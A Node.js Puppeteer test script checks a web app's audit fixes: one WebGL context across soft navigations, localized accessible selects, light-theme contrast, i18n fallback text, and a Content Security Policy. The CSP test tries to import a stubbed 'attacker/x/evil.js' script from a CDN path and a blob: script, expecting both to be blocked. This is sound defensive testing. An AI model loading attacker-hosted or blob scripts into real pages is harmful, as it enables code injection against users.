#!/usr/bin/env node
/* v48 audit-fix browser checks (run by tests/test_audit_fixes.py):
   - liquid.js: ONE WebGL context / canvas across soft navigations,
     canvas after the skip link, no growing document listeners (F1/F3)
   - glass selects: localized label, relabel on language change and
     on programmatic .value, ARIA combobox, Esc (F4/F5/H3)
   - light theme: readable text on a light page (H1)
   - i18n failure keeps the static fallback text (H2)
   - CSP: the pinned WebLLM path imports with script-src that has no
     blob: (served locally from a stub, no network) */
import { spawn } from "node:child_process";
import http from "node:http";
import puppeteer from "puppeteer-core";

const ROOT = process.cwd();
const PORT = 8141;
const CHROME = process.env.CHROME_PATH;
let failures = 0;
const check = (name, ok, extra = "") => {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${extra ? " — " + extra : ""}`);
  if (!ok) failures++;
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const server = spawn("python3", ["-m", "http.server", String(PORT),
  "--bind", "127.0.0.1"], { cwd: ROOT, stdio: "ignore" });
const ready = () => new Promise((res) => {
  const tick = () => http.get(`http://127.0.0.1:${PORT}/web/index.html`,
    (r) => { r.resume(); res(); }).on("error", () => setTimeout(tick, 200));
  tick();
});
const base = `http://127.0.0.1:${PORT}/web/`;
let browser;
function hermetic(page, extra) {
  return page.setRequestInterception(true).then(() => page.on("request", (r) => {
    const u = r.url();
    if (extra && extra(r)) return;
    if (u.startsWith(`http://127.0.0.1:${PORT}/`)) return r.continue();
    return r.respond({ status: 200, contentType: "application/json",
      headers: { "Access-Control-Allow-Origin": "*" }, body: "{}" });
  }));
}
try {
  await ready();
  browser = await puppeteer.launch({ executablePath: CHROME, headless: true,
    args: ["--no-sandbox", "--enable-unsafe-swiftshader", "--use-gl=angle",
           "--use-angle=swiftshader", "--ignore-gpu-blocklist"] });

  /* ---- soft navigation: one WebGL context, skip link first ---- */
  const page = await browser.newPage();
  await page.setViewport({ width: 390, height: 844 });
  await page.evaluateOnNewDocument(() => {
    window.__ctx = 0; window.__docClicks = 0;
    const gc = HTMLCanvasElement.prototype.getContext;
    HTMLCanvasElement.prototype.getContext = function (t, o) {
      const c = gc.call(this, t, o); if (c && /webgl/.test(t)) window.__ctx++; return c; };
    const oa = EventTarget.prototype.addEventListener;
    EventTarget.prototype.addEventListener = function (t, f, o) {
      if (this === document && t === "click") window.__docClicks++;
      return oa.call(this, t, f, o); };
  });
  const errors = [];
  page.on("pageerror", (e) => errors.push(String(e)));
  await hermetic(page);
  await page.goto(base + "tools.html?quality=full", { waitUntil: "load" });
  await sleep(1500);
  const info = () => page.evaluate(() => ({
    ctx: window.__ctx, canvases: document.querySelectorAll("canvas#gl").length,
    clicks: window.__docClicks,
    first: document.body.firstElementChild.className,
    connected: !!(document.getElementById("gl") || {}).isConnected }));
  const start = await info();
  for (const href of ["squad.html?quality=full", "rotation.html?quality=full", "tools.html?quality=full"]) {
    await page.evaluate((h) => { const a = document.createElement("a"); a.href = h;
      document.querySelector("main").appendChild(a); a.click(); }, href);
    await sleep(1800);
  }
  const end = await info();
  check("soft-nav: one WebGL context and one #gl canvas after 3 page changes",
    end.ctx <= 1 && end.canvases === 1 && end.connected, JSON.stringify({ start, end }));
  check("soft-nav: document click listeners do not grow", end.clicks === start.clicks,
    JSON.stringify({ start: start.clicks, end: end.clicks }));
  check("skip link stays the first element of <body>", end.first.indexOf("skip-link") !== -1, end.first);
  check("no page errors during soft navigation", errors.length === 0, errors.slice(0, 3).join(" | "));

  /* ---- glass select on rotation.html ---- */
  const p2 = await browser.newPage();
  await p2.setViewport({ width: 390, height: 844 });
  await hermetic(p2);
  await p2.goto(base + "rotation.html", { waitUntil: "load" });
  await sleep(1500);
  const lab = () => p2.evaluate(() => {
    const s = document.getElementById("rotation-tz");
    const b = s.closest(".glass-select").querySelector(".glass-select-btn");
    return { sel: s.options[s.selectedIndex].textContent.trim(), btn: b.textContent.trim(),
             role: b.getAttribute("role"), tab: s.tabIndex, lang: document.documentElement.lang };
  });
  const fa = await lab();
  check("glass select label = localized selected option (fa)", fa.btn === fa.sel && /[\u0600-\u06FF]/.test(fa.btn), JSON.stringify(fa));
  check("glass select is an ARIA combobox; native select out of tab order", fa.role === "combobox" && fa.tab === -1);
  await p2.click("#lang-toggle"); await sleep(1200);
  const en = await lab();
  check("glass select relabels on language change (en)", en.lang === "en" && en.btn === en.sel && !/[\u0600-\u06FF]/.test(en.btn), JSON.stringify(en));
  const prog = await p2.evaluate(() => { const s = document.getElementById("rotation-tz");
    s.selectedIndex = s.options.length - 1;
    return s.closest(".glass-select").querySelector(".glass-select-btn").textContent.trim() === s.options[s.selectedIndex].textContent.trim(); });
  check("glass select relabels on programmatic selectedIndex", prog);
  await p2.focus(".glass-select-btn"); await p2.keyboard.press("ArrowDown"); await sleep(100);
  const opened = await p2.evaluate(() => !!document.querySelector(".glass-select-list[role=listbox]"));
  await p2.keyboard.press("Escape"); await sleep(100);
  const closed = await p2.evaluate(() => !document.querySelector(".glass-select-list"));
  check("ArrowDown opens the listbox, Escape closes it", opened && closed);

  /* ---- light theme readable ---- */
  const p3 = await browser.newPage();
  await p3.setViewport({ width: 390, height: 844 });
  await p3.evaluateOnNewDocument(() => { try { localStorage.setItem("dft-theme", "light"); } catch (e) {} });
  await hermetic(p3);
  await p3.goto(base + "index.html", { waitUntil: "load" });
  await sleep(1200);
  const light = await p3.evaluate(() => {
    const lum = (c) => { const m = c.match(/\d+(\.\d+)?/g).map(Number); return (0.2126 * m[0] + 0.7152 * m[1] + 0.0722 * m[2]) / 255; };
    const body = getComputedStyle(document.body);
    const card = document.querySelector(".card, .dash-card, .quick-card");
    return { theme: document.documentElement.getAttribute("data-theme"),
             bgLum: lum(body.backgroundColor), textLum: lum(body.color),
             card: card ? getComputedStyle(card).color : null,
             gl: getComputedStyle(document.getElementById("gl")).display };
  });
  check("light theme: light page, dark text, WebGL canvas hidden",
    light.theme === "light" && light.bgLum > 0.8 && light.textLum < 0.3 && light.gl === "none", JSON.stringify(light));

  /* ---- i18n fetch failure keeps static fallback text ---- */
  const p4 = await browser.newPage();
  await p4.setViewport({ width: 390, height: 844 });
  await hermetic(p4, (r) => { if (r.url().includes("/i18n/")) { r.respond({ status: 503, body: "" }); return true; } return false; });
  await p4.goto(base + "codes.html", { waitUntil: "load" });
  await sleep(1500);
  const keys = await p4.evaluate(() => {
    const texts = [document.title, ...[...document.querySelectorAll("[data-i18n]")].map((n) => n.textContent.trim())];
    return texts.filter((t) => /^[a-z_]+(\.[a-z0-9_]+)+$/.test(t)).slice(0, 5);
  });
  check("i18n failure: no raw i18n keys written over the static text", keys.length === 0, JSON.stringify(keys));

  /* ---- CSP: pinned WebLLM path, no blob: in script-src ---- */
  const p5 = await browser.newPage();
  await hermetic(p5, (r) => {
    const u = r.url();
    if (u === "https://cdn.jsdelivr.net/npm/@mlc-ai/web-llm@0.2.89/+esm") {
      r.respond({ status: 200, contentType: "text/javascript",
        headers: { "Access-Control-Allow-Origin": "*" },
        body: "export const CreateMLCEngine = () => 'stub';" });
      return true;
    }
    if (u.startsWith("https://cdn.jsdelivr.net/gh/")) {
      r.respond({ status: 200, contentType: "text/javascript",
        headers: { "Access-Control-Allow-Origin": "*" }, body: "window.__evil = 1;" });
      return true;
    }
    return false;
  });
  await p5.goto(base + "assistant.html", { waitUntil: "load" });
  const csp = await p5.evaluate(async () => {
    const out = {};
    try { const m = await import("https://cdn.jsdelivr.net/npm/@mlc-ai/web-llm@0.2.89/+esm"); out.pinned = typeof m.CreateMLCEngine; }
    catch (e) { out.pinned = "blocked"; }
    try { await import("https://cdn.jsdelivr.net/gh/attacker/x/evil.js"); out.other = "loaded"; }
    catch (e) { out.other = "blocked"; }
    try { const u = URL.createObjectURL(new Blob(["window.__blob=1"], { type: "text/javascript" }));
          await import(u); out.blob = "loaded"; } catch (e) { out.blob = "blocked"; }
    return out;
  });
  check("CSP allows the pinned WebLLM bundle", csp.pinned === "function", JSON.stringify(csp));
  check("CSP blocks other jsDelivr paths and blob: scripts", csp.other === "blocked" && csp.blob === "blocked", JSON.stringify(csp));
} catch (err) {
  console.log("FAIL  harness error — " + (err && err.stack || err));
  failures++;
} finally {
  if (browser) await browser.close();
  server.kill();
}
if (failures) { console.log(`${failures} AUDIT-FIX CHECK(S) FAILED`); process.exit(1); }
console.log("ALL AUDIT-FIX CHECKS PASSED");
